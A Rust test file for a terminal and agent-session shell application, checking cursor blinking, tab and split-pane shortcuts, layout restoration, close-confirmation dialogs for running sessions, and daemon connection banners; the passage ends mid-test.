use gpui::Focusable as _;
use gpui::{Entity, Modifiers, Point, TestAppContext, VisualTestContext, point, px};

use super::*;

use krill_proto::SessionId;
#[gpui::test]
fn cursor_blink_stops_when_hidden_or_inactive_and_restarts_visible(cx: &mut TestAppContext) {
    use krill_proto::screen::{CursorShape, CursorStyle, Op, Revision, Seq, encode_update};
    let (view, cx) = open(cx, state_path("cursor-cpu"));
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    let frame = |s: &mut Shell, bytes: &[u8], cx: &mut Context<Shell>| {
        let (kind, body) = ipc::read_frame(&mut &bytes[..]).unwrap().unwrap();
        assert!(s.on_frame(pane, kind, &body, cx));
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, krill_proto::SessionId(41), ours, cx);
            s.layout.set_session(pane, krill_proto::SessionId(41));
            s.on_window_active_changed(true, cx);
            let update = encode_update(
                Revision(1),
                Seq(0),
                vec![
                    Op::Reset { cols: 8, lines: 2 },
                    Op::CursorStyle(CursorStyle {
                        shape: CursorShape::Bar,
                        blink: true,
                    }),
                ],
            )
            .unwrap();
            frame(s, &update[0], cx);
            s.sync_cursor_blink(true, cx);
            assert!(s.cursor_blink.is_some());
            s.on_window_active_changed(false, cx);
            assert!(s.cursor_blink.is_none());
            s.on_window_active_changed(true, cx);
            assert!(s.cursor_blink.as_ref().is_some_and(|(_, hidden)| !hidden));

            s.layout.set_chat_view(pane, true);
            s.sync_cursor_blink(true, cx);
            assert!(s.cursor_blink.is_none());
            s.layout.set_chat_view(pane, false);
            s.sync_cursor_blink(true, cx);
            assert!(s.cursor_blink.is_some());

            s.open_settings(krill_app_core::settings::AdminTab::Appearance, None, cx);
            s.sync_cursor_blink(true, cx);
            assert!(s.cursor_blink.is_none());
            s.close_settings(None, cx);
            s.sync_cursor_blink(true, cx);
            assert!(s.cursor_blink.is_some());
            s.dashboard(cx);
            s.sync_cursor_blink(true, cx);
            assert!(s.cursor_blink.is_none());
            s.close_dashboard(None, cx);
            s.sync_cursor_blink(true, cx);
            assert!(s.cursor_blink.is_some());

            let terminal_layout = s.layout.clone();
            s.layout.open_file("/tmp/cursor-file-view.txt".into());
            s.sync_cursor_blink(true, cx);
            assert!(s.cursor_blink.is_none());
            s.layout = terminal_layout;
            s.sync_cursor_blink(true, cx);
            assert!(s.cursor_blink.is_some());

            let mut cursor = s.live[&pane].pane.shown().cursor;
            cursor.visible = false;
            let update = encode_update(Revision(2), Seq(0), vec![Op::Cursor(cursor)]).unwrap();
            frame(s, &update[0], cx);
            s.sync_cursor_blink(true, cx);
            assert!(s.cursor_blink.is_none());
        });
    });
}

#[gpui::test]
fn cursor_blink_keeps_blinking_after_four_seconds(cx: &mut TestAppContext) {
    use krill_proto::screen::{CursorShape, CursorStyle, Op, Revision, Seq, encode_update};
    let (view, cx) = open(cx, state_path("cursor-blink-forever"));
    cx.update(|window, _| window.activate_window());
    cx.run_until_parked();
    let (ours, _theirs) = UnixStream::pair().unwrap();
    let pane = layout_of(&view, cx).active_tab().focused;
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.attach_test(pane, SessionId(42), ours, cx);
            s.layout.set_session(pane, SessionId(42));
            let update = encode_update(
                Revision(1),
                Seq(0),
                vec![
                    Op::Reset { cols: 8, lines: 2 },
                    Op::CursorStyle(CursorStyle {
                        shape: CursorShape::Bar,
                        blink: true,
                    }),
                ],
            )
            .unwrap();
            let (kind, body) = ipc::read_frame(&mut &update[0][..]).unwrap().unwrap();
            assert!(s.on_frame(pane, kind, &body, cx));
            s.sync_cursor_blink(true, cx);
        });
    });
    let hidden = |cx: &mut VisualTestContext| {
        cx.update(|_, cx| {
            view.read(cx)
                .cursor_blink
                .as_ref()
                .map(|(_, hidden)| *hidden)
        })
    };
    assert_eq!(hidden(cx), Some(false));
    for tick in 1..=20 {
        cx.executor().advance_clock(CURSOR_BLINK);
        cx.run_until_parked();
        assert_eq!(
            hidden(cx),
            Some(tick % 2 == 1),
            "cursor must still blink at tick {tick} ({}ms)",
            CURSOR_BLINK.as_millis() * tick
        );
    }
}

use krill_proto::control::Program;

pub(super) fn state_path(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("mk-shell-{}-{name}", std::process::id()));
    std::fs::remove_dir_all(&dir).ok();
    dir.join("layout.bin")
}

pub(super) fn open(
    cx: &mut TestAppContext,
    path: PathBuf,
) -> (Entity<Shell>, &mut VisualTestContext) {
    let state_dir = path.parent().map(std::path::Path::to_path_buf);
    cx.update(|cx| {
        gpui_component::init(cx);
        bind_keys(cx);
        krill_app_core::settings::init_at(state_dir, cx);
    });
    let (view, cx) = cx.add_window_view(|_, cx| Shell::new(Some(path), cx));
    cx.run_until_parked();
    cx.update(|window, cx| {
        let focus = view.read(cx).focus.clone();
        window.focus(&focus, cx);
    });
    // Startup disk restoration and settings reads now complete asynchronously.
    cx.run_until_parked();
    (view, cx)
}

/// 왼쪽 버튼을 누른 채 `from`에서 `to`로 끌고 놓는다.
fn drag(cx: &mut VisualTestContext, from: Point<Pixels>, to: Point<Pixels>) {
    let none = Modifiers::default();
    cx.simulate_mouse_down(from, MouseButton::Left, none);
    let mid = point((from.x + to.x) / 2., (from.y + to.y) / 2.);
    cx.simulate_mouse_move(mid, MouseButton::Left, none);
    cx.simulate_mouse_move(to, MouseButton::Left, none);
    cx.simulate_mouse_up(to, MouseButton::Left, none);
    cx.run_until_parked();
}

/// 탭 넘침 메뉴(⌄)를 열고 키보드로 항목을 고른다. 위쪽 항목 순서: 채팅 보기, 상하 분할, 오른쪽 패널, 저장 명령, 맥락 복사.
pub(super) fn pick_overflow(cx: &mut VisualTestContext, keys: &str) {
    let menu = cx.debug_bounds("titlebar-more").unwrap();
    cx.simulate_click(menu.center(), Modifiers::default());
    cx.run_until_parked();
    cx.simulate_keystrokes(keys);
    cx.run_until_parked();
}

pub(super) fn layout_of(view: &Entity<Shell>, cx: &mut VisualTestContext) -> Layout {
    cx.run_until_parked();
    cx.update(|_, cx| {
        view.read(cx).flush_layout();
        view.read(cx).layout.clone()
    })
}

#[gpui::test]
fn keys_drag_and_restart_restore(cx: &mut TestAppContext) {
    let path = state_path("e2e");
    let (view, cx) = open(cx, path.clone());

    // 탭 10개, 마지막 탭에 분할 4번(칸 5개).
    for _ in 0..9 {
        cx.simulate_keystrokes("cmd-t");
    }
    cx.simulate_keystrokes("cmd-d cmd-shift-d cmd-d cmd-shift-d");
    let l = layout_of(&view, cx);
    assert_eq!(l.tabs().len(), 10);
    assert_eq!(l.active(), 9);
    let PaneTree::Split { axis, .. } = &l.active_tab().root else {
        panic!("active tab should be split");
    };
    assert_eq!(*axis, Axis::Horizontal);

    let size = cx.update(|window, _| window.viewport_size());
    let (w, h) = (f32::from(size.width), f32::from(size.height));
    let y = h * 0.75;

    // 사이드바 너비 드래그: 분할선은 x = 240..245.
    drag(cx, point(px(242.), px(y)), point(px(400.), px(y)));
    let l = layout_of(&view, cx);
    assert!((l.sidebar_width - 400.).abs() < 0.5, "{}", l.sidebar_width);

    // 루트 좌우 분할 비율 드래그: 가운데 열은 x = 405..w-285, 분할선은 그 가운데.
    let (left, center) = (405., w - 285. - 405.);
    let line = left + center / 2. + 2.;
    drag(cx, point(px(line), px(y)), point(px(left + 100.), px(y)));
    let l = layout_of(&view, cx);
    let PaneTree::Split { ratio, .. } = l.active_tab().root else {
        panic!("active tab should be split");
    };
    assert!((ratio - 100. / center).abs() < 0.01, "ratio {ratio}");

    // 최소 50px: 왼쪽 끝까지 끌어도 첫 칸은 50px.
    let line = f32::from(cx.debug_bounds("split-[]").unwrap().center().x);
    drag(cx, point(px(line), px(y)), point(px(0.), px(y)));
    let l = layout_of(&view, cx);
    let PaneTree::Split { ratio, .. } = l.active_tab().root else {
        panic!("active tab should be split");
    };
    assert!((ratio - 50. / center).abs() < 0.01, "ratio {ratio}");

    // 놓을 때 저장됐고, 재시작(새 Shell)은 같은 레이아웃을 복원한다.
    assert_eq!(Layout::load(&path).unwrap(), l);
    let restored = cx.update(|_, cx| cx.new(|cx| Shell::new(Some(path.clone()), cx)));
    cx.run_until_parked();
    assert_eq!(layout_of(&restored, cx), l);
}

#[gpui::test]
fn close_and_cycle_keys(cx: &mut TestAppContext) {
    let path = state_path("keys");
    let (view, cx) = open(cx, path.clone());
    cx.simulate_keystrokes("cmd-t cmd-t cmd-shift-] cmd-d cmd-w cmd-shift-w cmd-shift-[");
    let l = layout_of(&view, cx);
    // 3탭 → 다음 탭(0)으로 순환 → 분할 후 닫기 → 탭 0 닫기 → 2탭, 이전 탭으로.
    assert_eq!(l.tabs().len(), 2);
    assert_eq!(l.active(), 0);
    assert!(matches!(l.active_tab().root, PaneTree::Leaf(_)));
    assert_eq!(Layout::load(&path).unwrap(), l);
}

/// OWE-871: ⌘⌥⇧+화살표는 분할 배치대로 포커스를 옮긴다(⌘⌥화살표는 그대로 둔다).
#[gpui::test]
fn directional_focus_follows_geometry(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("pane-direction"));
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    let right = layout_of(&view, cx)
        .focused()
        .expect("split focuses the new pane");
    // ⌘⌥↓(순환)은 그대로 다음 칸으로 간다.
    cx.simulate_keystrokes("cmd-alt-down");
    let left = layout_of(&view, cx).focused().expect("cycle moves focus");
    assert_ne!(left, right);
    // 기하 이동: 왼쪽 끝에서는 그대로, 오른쪽으로는 간다.
    cx.simulate_keystrokes("cmd-alt-shift-left");
    assert_eq!(layout_of(&view, cx).focused(), Some(left));
    cx.simulate_keystrokes("cmd-alt-shift-right");
    assert_eq!(layout_of(&view, cx).focused(), Some(right));
    // 상하 분할이 없으면 위·아래는 그대로다.
    cx.simulate_keystrokes("cmd-alt-shift-up");
    assert_eq!(layout_of(&view, cx).focused(), Some(right));
    cx.simulate_keystrokes("cmd-alt-shift-down");
    assert_eq!(layout_of(&view, cx).focused(), Some(right));
    // 아래로 가른 뒤에는 위·아래로 오간다.
    cx.simulate_keystrokes("cmd-shift-d");
    let below = layout_of(&view, cx)
        .focused()
        .expect("split down focuses the new pane");
    assert_ne!(below, right);
    cx.simulate_keystrokes("cmd-alt-shift-up");
    assert_eq!(layout_of(&view, cx).focused(), Some(right));
}

/// OWE-871: 확대(줌) 상태면 패인 헤더에 배지와 해제 버튼이 보이고, 해제하면 2칸으로 돌아온다.
#[gpui::test]
fn zoom_badge_and_unzoom_button(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("pane-zoom-badge"));
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    let id = layout_of(&view, cx)
        .focused()
        .expect("split focuses a pane");
    cx.simulate_keystrokes("cmd-shift-enter");
    cx.run_until_parked();
    assert_eq!(
        cx.update(|_, cx| view.read(cx).layout.zoomed_pane()),
        Some(id)
    );
    let header: &'static str = Box::leak(format!("pane-header-{}", id.get()).into_boxed_str());
    let badge: &'static str = Box::leak(format!("pane-zoom-badge-{}", id.get()).into_boxed_str());
    assert!(
        cx.debug_bounds(badge).is_none(),
        "running pane header auto-hides until hovered"
    );
    let header_at = cx.debug_bounds(header).expect("zoomed header").center();
    let none = Modifiers::default();
    cx.simulate_mouse_move(header_at, None, none);
    cx.run_until_parked();
    assert!(
        cx.debug_bounds(badge).is_some(),
        "zoomed pane shows a badge on hover"
    );
    let unzoom: &'static str = Box::leak(format!("pane-unzoom-{}", id.get()).into_boxed_str());
    assert_eq!(
        cx.debug_bounds(unzoom).expect("unzoom button").size.height,
        px(20.),
        "pane header labels use the same compact control size as split/close icons"
    );
    let at = cx.debug_bounds(unzoom).expect("unzoom button").center();
    cx.simulate_mouse_down(at, MouseButton::Left, none);
    cx.simulate_mouse_up(at, MouseButton::Left, none);
    cx.run_until_parked();
    assert_eq!(cx.update(|_, cx| view.read(cx).layout.zoomed_pane()), None);
    assert_eq!(layout_of(&view, cx).visible().len(), 2);
    assert!(cx.debug_bounds(badge).is_none());
}

/// OWE-871: 패인 헤더 ×는 ⌘W처럼 세션을 데몬에서 끝내고 확대 상태를 푼다.
#[gpui::test]
fn pane_header_close_records_and_unzooms(cx: &mut TestAppContext) {
    use krill_proto::SessionId;
    let (view, cx) = open(cx, state_path("pane-close-record"));
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    let id = layout_of(&view, cx)
        .focused()
        .expect("split focuses a pane");
    view.update(cx, |s, _| {
        s.layout.set_session(id, SessionId(7));
    });
    cx.simulate_keystrokes("cmd-shift-enter");
    cx.run_until_parked();
    assert_eq!(
        cx.update(|_, cx| view.read(cx).layout.zoomed_pane()),
        Some(id)
    );
    let header: &'static str = Box::leak(format!("pane-header-{}", id.get()).into_boxed_str());
    let header_at = cx.debug_bounds(header).expect("zoomed header").center();
    let badge: &'static str = Box::leak(format!("pane-zoom-badge-{}", id.get()).into_boxed_str());
    assert!(
        cx.debug_bounds(badge).is_none(),
        "running pane header auto-hides before hover"
    );
    let none = Modifiers::default();
    cx.simulate_mouse_move(header_at, None, none);
    cx.run_until_parked();
    assert!(
        cx.debug_bounds(badge).is_some(),
        "zoomed badge shows on hover"
    );
    let (split_count, is_split) = cx.update(|_, cx| {
        let s = view.read(cx);
        (s.layout.visible().len(), s.layout.visible().len() > 1)
    });
    assert!(is_split, "split panes present, got {split_count}");
    let close: &'static str = Box::leak(format!("pane-close-{}", id.get()).into_boxed_str());
    let at = cx
        .debug_bounds(close)
        .expect("header close button")
        .center();
    cx.simulate_mouse_down(at, MouseButton::Left, none);
    cx.simulate_mouse_up(at, MouseButton::Left, none);
    cx.run_until_parked();
    let (zoomed, panes, closed) = cx.update(|_, cx| {
        let s = view.read(cx);
        (
            s.layout.zoomed_pane(),
            s.layout.visible().len(),
            s.closed_sessions.clone(),
        )
    });
    assert_eq!(zoomed, None);
    assert_eq!(panes, 1);
    assert!(
        closed.contains(&SessionId(7)),
        "closed pane ends its session"
    );
}

/// OWE-872 테스트용: 칸에 세션을 붙이고 사이드바에 실행 중(`Working`) 스냅샷을 연결한다.
fn attach_running(
    view: &Entity<Shell>,
    cx: &mut VisualTestContext,
    pane: PaneId,
    sid: krill_proto::SessionId,
) {
    use std::sync::Arc;
    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }
    let session = sidebar::Session {
        id: sid,
        status: krill_proto::control::AgentStatus {
            state: krill_proto::control::AgentState::Working,
            agent: "claude".into(),
            ..krill_proto::control::AgentStatus::UNKNOWN
        },
        worktree: None,
        cwd: None,
        account: None,
    };
    let snapshot = sidebar::Snapshot {
        sessions: vec![session],
        trees: std::collections::BTreeMap::default(),
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.layout.set_session(pane, sid);
            s.sidebar
                .update(cx, |b, cx| b.connect_source(Arc::new(Memory(snapshot)), cx));
        });
    });
    cx.run_until_parked();
}

fn click(cx: &mut VisualTestContext, selector: &'static str) {
    let at = cx.debug_bounds(selector).expect(selector).center();
    let none = Modifiers::default();
    cx.simulate_mouse_down(at, MouseButton::Left, none);
    cx.simulate_mouse_up(at, MouseButton::Left, none);
    cx.run_until_parked();
}

/// OWE-872: 실행 중인 탭을 닫으면 확인 대화상자가 뜨고, '닫기'를 눌러야 닫힌다.
#[gpui::test]
fn running_tab_close_asks_then_confirms(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("running-tab"));
    cx.simulate_keystrokes("cmd-t");
    cx.run_until_parked();
    let pane = layout_of(&view, cx).tabs()[1].focused;
    attach_running(&view, cx, pane, krill_proto::SessionId(21));
    cx.update(|_, cx| view.update(cx, |s, cx| s.request_close_tab(1, cx)));
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 2);
    assert!(cx.debug_bounds("running-close-dialog").is_some());
    click(cx, "confirm-running-close");
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);
    assert!(cx.debug_bounds("running-close-dialog").is_none());
}

/// OWE-872: 실행 중인 탭 닫기 확인에서 취소하면 탭이 남는다.
#[gpui::test]
fn running_tab_close_cancel_keeps_tab(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("running-tab-cancel"));
    cx.simulate_keystrokes("cmd-t");
    cx.run_until_parked();
    let pane = layout_of(&view, cx).tabs()[1].focused;
    attach_running(&view, cx, pane, krill_proto::SessionId(22));
    cx.update(|_, cx| view.update(cx, |s, cx| s.request_close_tab(1, cx)));
    cx.run_until_parked();
    assert!(cx.debug_bounds("running-close-dialog").is_some());
    click(cx, "cancel-running-close");
    assert_eq!(layout_of(&view, cx).tabs().len(), 2);
    assert!(cx.debug_bounds("running-close-dialog").is_none());
}

/// OWE-872: 실행 중이지 않은 탭은 묻지 않고 바로 닫힌다.
#[gpui::test]
fn idle_tab_close_needs_no_confirm(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("idle-tab"));
    cx.simulate_keystrokes("cmd-t");
    cx.run_until_parked();
    cx.update(|_, cx| view.update(cx, |s, cx| s.request_close_tab(1, cx)));
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);
    assert!(cx.debug_bounds("running-close-dialog").is_none());
}

/// OWE-872: 실행 중인 칸을 닫으면 확인 대화상자가 뜨고, 취소하면 칸이 남는다.
#[gpui::test]
fn running_pane_close_asks_then_cancels(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("running-pane"));
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    let pane = layout_of(&view, cx)
        .focused()
        .expect("split focuses a pane");
    attach_running(&view, cx, pane, krill_proto::SessionId(23));
    cx.update(|_, cx| view.update(cx, |s, cx| s.maybe_close_pane(pane, cx)));
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).visible().len(), 2);
    assert!(cx.debug_bounds("running-close-dialog").is_some());
    click(cx, "cancel-running-close");
    assert_eq!(layout_of(&view, cx).visible().len(), 2);
}

/// OWE-872: '다시 묻지 않기'를 고르고 닫으면 설정이 꺼지고(`settings.toml` 영속) 다음부터 묻지 않는다.
#[gpui::test]
fn running_close_dont_ask_persists(cx: &mut TestAppContext) {
    let path = state_path("running-dont-ask");
    let (view, cx) = open(cx, path.clone());
    cx.simulate_keystrokes("cmd-t");
    cx.run_until_parked();
    let pane = layout_of(&view, cx).tabs()[1].focused;
    attach_running(&view, cx, pane, krill_proto::SessionId(24));
    cx.update(|_, cx| view.update(cx, |s, cx| s.request_close_tab(1, cx)));
    cx.run_until_parked();
    assert!(cx.debug_bounds("running-close-dialog").is_some());
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            if let Some((_, dont_ask)) = s.pending_running_close.as_mut() {
                *dont_ask = true;
            }
            s.confirm_running_close(cx);
        });
    });
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 1);
    assert!(!cx.update(|_, cx| krill_app_core::settings::confirm_running_close(cx)));
    let body = std::fs::read_to_string(path.parent().unwrap().join("settings.toml"))
        .expect("settings.toml persisted");
    assert!(
        body.contains("confirm_running_close = false"),
        "unexpected settings.toml: {body}"
    );
}

/// 에이전트만 끝나고 PTY에 로그인 셸이 남으면 칸은 그대로 일반 터미널이 된다.
#[gpui::test]
fn ended_agent_keeps_its_pane_as_a_plain_terminal(cx: &mut TestAppContext) {
    use krill_proto::control::{AgentState, AgentStatus, Create, Source as StatusSource};
    use std::sync::Arc;
    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }
    let (view, cx) = open(cx, state_path("ended-agent-keeps-pane"));
    let pane = layout_of(&view, cx).focused().expect("focused pane");
    cx.update(|_, cx| {
        view.update(cx, |s, _| {
            s.layout.set_session(pane, SessionId(41));
            s.layout.set_launch(
                pane,
                Create {
                    program: Program::Agent {
                        id: "claude".into(),
                    },
                    cwd: b"/tmp/repo".to_vec(),
                    cols: 80,
                    rows: 24,
                    account: Some("claude-work".into()),
                },
            );
        });
    });
    let snapshot = sidebar::Snapshot {
        sessions: vec![sidebar::Session {
            id: SessionId(41),
            status: AgentStatus {
                state: AgentState::Unknown,
                source: Some(StatusSource::Process),
                ..AgentStatus::UNKNOWN
            },
            worktree: None,
            cwd: None,
            account: None,
        }],
        trees: std::collections::BTreeMap::default(),
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.sidebar
                .update(cx, |b, cx| b.connect_source(Arc::new(Memory(snapshot)), cx));
        });
    });
    cx.run_until_parked();

    let layout = layout_of(&view, cx);
    assert!(layout.pane_exists(pane), "the shell's pane must stay open");
    let launch = layout.launch(pane).expect("launch");
    assert_eq!(launch.program, Program::Login);
    assert_eq!(launch.account, None);
    assert_eq!(launch.cwd, b"/tmp/repo");
}

#[gpui::test]
fn ended_agent_hides_the_sticky_prompt_bar(cx: &mut TestAppContext) {
    use krill_proto::control::{AgentState, AgentStatus, Source as StatusSource};
    use std::sync::Arc;
    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }
    let (view, cx) = open(cx, state_path("ended-agent-hides-prompt-bar"));
    let pane = layout_of(&view, cx).focused().expect("focused pane");
    let sid = SessionId(42);
    let snapshot = sidebar::Snapshot {
        sessions: vec![sidebar::Session {
            id: sid,
            status: AgentStatus {
                state: AgentState::Unknown,
                source: Some(StatusSource::Process),
                ..AgentStatus::UNKNOWN
            },
            worktree: None,
            cwd: None,
            account: None,
        }],
        trees: std::collections::BTreeMap::default(),
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.layout.set_session(pane, sid);
            s.sidebar
                .update(cx, |b, cx| b.connect_source(Arc::new(Memory(snapshot)), cx));
        });
    });
    cx.run_until_parked();
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.sidebar
                .update(cx, |b, cx| b.record_local_prompt(sid, "fix the bug", cx));
            cx.notify();
        });
    });
    cx.run_until_parked();
    cx.update(|window, cx| window.draw(cx).clear(cx));

    let bar: &'static str = Box::leak(format!("sticky-prompt-bar-{}", pane.get()).into_boxed_str());
    assert!(
        cx.debug_bounds(bar).is_none(),
        "a pane back at its shell must not show the agent's last prompt"
    );
}

/// D-01: 닫기 확인창이 떠 있는 사이 앞쪽 탭이 정리돼 번호가 당겨져도 확인은 원래 고른 탭만 닫는다.
#[gpui::test]
fn close_confirm_survives_earlier_tab_pruned(cx: &mut TestAppContext) {
    use krill_proto::control::{AgentState, AgentStatus, Source as StatusSource};
    use std::sync::Arc;
    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }
    let session = |id, state, source| sidebar::Session {
        id: SessionId(id),
        status: AgentStatus {
            state,
            source,
            agent: "claude".into(),
            ..AgentStatus::UNKNOWN
        },
        worktree: None,
        cwd: None,
        account: None,
    };
    let (view, cx) = open(cx, state_path("close-confirm-prune"));
    cx.simulate_keystrokes("cmd-t");
    cx.simulate_keystrokes("cmd-t");
    cx.run_until_parked();
    let panes: Vec<PaneId> = layout_of(&view, cx)
        .tabs()
        .iter()
        .map(|t| t.focused)
        .collect();
    assert_eq!(panes.len(), 3);
    let connect = |cx: &mut VisualTestContext, first: AgentState, source| {
        let snapshot = sidebar::Snapshot {
            sessions: vec![
                session(31, first, source),
                session(32, AgentState::Working, None),
                session(33, AgentState::Working, None),
            ],
            trees: std::collections::BTreeMap::default(),
        };
        cx.update(|_, cx| {
            view.update(cx, |s, cx| {
                s.sidebar
                    .update(cx, |b, cx| b.connect_source(Arc::new(Memory(snapshot)), cx));
            });
        });
        cx.run_until_parked();
    };
    cx.update(|_, cx| {
        view.update(cx, |s, _| {
            for (pane, sid) in panes.iter().zip([31, 32, 33]) {
                s.layout.set_session(*pane, SessionId(sid));
            }
        });
    });
    connect(cx, AgentState::Working, None);
    cx.update(|_, cx| view.update(cx, |s, cx| s.request_close_tab(1, cx)));
    cx.run_until_parked();
    assert!(cx.debug_bounds("running-close-dialog").is_some());

    connect(cx, AgentState::Exited, Some(StatusSource::Process));
    assert_eq!(
        layout_of(&view, cx).tabs().len(),
        2,
        "exited session's tab is pruned while the dialog is open"
    );
    click(cx, "confirm-running-close");
    cx.run_until_parked();

    let layout = layout_of(&view, cx);
    assert_eq!(layout.tabs().len(), 1);
    assert_eq!(
        layout.session(layout.tabs()[0].focused),
        Some(SessionId(33))
    );
    let closed = cx.update(|_, cx| view.read(cx).closed_sessions.clone());
    assert!(closed.contains(&SessionId(32)), "{closed:?}");
    assert!(!closed.contains(&SessionId(33)), "{closed:?}");
}

/// OWE-872 테스트용: 일반 셸(`AgentState::Unknown`)에 전경 프로세스 이름만 있는 스냅샷을 연결한다.
fn attach_foreground(
    view: &Entity<Shell>,
    cx: &mut VisualTestContext,
    panes: &[(PaneId, krill_proto::SessionId, &str)],
) {
    use std::sync::Arc;
    struct Memory(sidebar::Snapshot);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            Ok(self.0.clone())
        }
    }
    let sessions = panes
        .iter()
        .map(|(_, sid, process)| sidebar::Session {
            id: *sid,
            status: krill_proto::control::AgentStatus {
                state: krill_proto::control::AgentState::Unknown,
                foreground: Some((*process).into()),
                ..krill_proto::control::AgentStatus::UNKNOWN
            },
            worktree: None,
            cwd: None,
            account: None,
        })
        .collect();
    let snapshot = sidebar::Snapshot {
        sessions,
        trees: std::collections::BTreeMap::default(),
    };
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            for (pane, sid, _) in panes {
                s.layout.set_session(*pane, *sid);
            }
            s.sidebar
                .update(cx, |b, cx| b.connect_source(Arc::new(Memory(snapshot)), cx));
        });
    });
    cx.run_until_parked();
}

/// OWE-872: 일반 셸에서 에이전트가 아니더라도 전경 프로세스(예: `npm`, `cargo`)가 돌고 있으면
/// 탭·칸을 닫을 때 확인 대화상자를 띄우고 프로세스 이름을 문구에 표시한다.
#[gpui::test]
fn foreground_process_close_asks_and_shows_process_name(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("fg-proc-close"));
    cx.simulate_keystrokes("cmd-t");
    cx.run_until_parked();
    let pane = layout_of(&view, cx).tabs()[1].focused;
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    let split_pane = layout_of(&view, cx)
        .focused()
        .expect("split focuses a pane");
    assert_ne!(pane, split_pane);
    attach_foreground(
        &view,
        cx,
        &[
            (pane, krill_proto::SessionId(25), "npm"),
            (split_pane, krill_proto::SessionId(26), "cargo"),
        ],
    );

    // 분할 칸 닫기에서 전경 프로세스 이름을 표시하고 확인 시 닫힌다.
    cx.update(|_, cx| view.update(cx, |s, cx| s.maybe_close_pane(split_pane, cx)));
    cx.run_until_parked();
    assert!(cx.debug_bounds("running-close-dialog").is_some());
    let pane_detail = cx.update(|_, cx| view.read(cx).running_close_detail(cx).unwrap());
    assert!(
        pane_detail.contains("cargo"),
        "expected process name in: {pane_detail}"
    );
    click(cx, "confirm-running-close");
    assert_eq!(layout_of(&view, cx).visible().len(), 1);

    // 남은 탭 닫기에서도 전경 프로세스 이름을 표시하고 취소 시 탭이 남는다.
    cx.update(|_, cx| view.update(cx, |s, cx| s.request_close_tab(1, cx)));
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).tabs().len(), 2);
    assert!(cx.debug_bounds("running-close-dialog").is_some());
    let detail = cx.update(|_, cx| view.read(cx).running_close_detail(cx).unwrap());
    assert!(detail.contains("npm"), "expected process name in: {detail}");
    assert!(
        krill_app_core::i18n::catalog::shell::RUNNING_CLOSE_PROCESS_DETAIL
            .in_language(krill_app_core::i18n::Language::En)
            .contains("{process}")
    );
    click(cx, "cancel-running-close");
    assert_eq!(layout_of(&view, cx).tabs().len(), 2);
}

/// MK-025·MK-026: 데몬 기동 실패 이유와 끊김이 셸 배너로 보이고, 다시 붙으면 사라진다.
#[gpui::test]
fn daemon_link_shows_banner(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("daemon"));
    let banner = |cx: &mut VisualTestContext| cx.update(|_, cx| view.read(cx).link.banner());
    assert_eq!(banner(cx), None);
    let failed = Link::Failed(daemon::Error::Timeout.to_string());
    cx.update(|_, cx| view.update(cx, |s, cx| s.set_link(failed, cx)));
    cx.run_until_parked();
    let b = banner(cx).unwrap();
    let expected = daemon::Error::Timeout.to_string();
    assert!(b.contains(&expected), "{b}");
    cx.update(|_, cx| view.update(cx, |s, cx| s.set_link(Link::Down, cx)));
    cx.run_until_parked();
    assert!(
        banner(cx)
            .unwrap()
            .contains(krill_app_core::i18n::catalog::link::RECONNECTING.get())
    );
    cx.update(|_, cx| view.update(cx, |s, cx| s.set_link(Link::Up, cx)));
    cx.run_until_parked();
    assert_eq!(banner(cx), None);
}

/// 재연결 완료는 정상 화면 복귀로 충분하다. 세션 목록을 받아도 별도 토스트를 띄우지 않는다.
#[gpui::test]
fn reconnect_restores_session_list_without_success_toast(cx: &mut TestAppContext) {
    struct Memory(sidebar::Snapshot, Arc<std::sync::atomic::AtomicUsize>);
    impl sidebar::Source for Memory {
        fn fetch(&self) -> std::io::Result<sidebar::Snapshot> {
            self.1.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
            Ok(self.0.clone())
        }
    }
    let (view, cx) = open(cx, state_path("reconnected"));
    let session = |id| sidebar::Session {
        id: krill_proto::SessionId(id),
        status: krill_proto::control::AgentStatus::UNKNOWN,
        worktree: None,
        cwd: None,
        account: None,
    };
    let snapshot = sidebar::Snapshot {
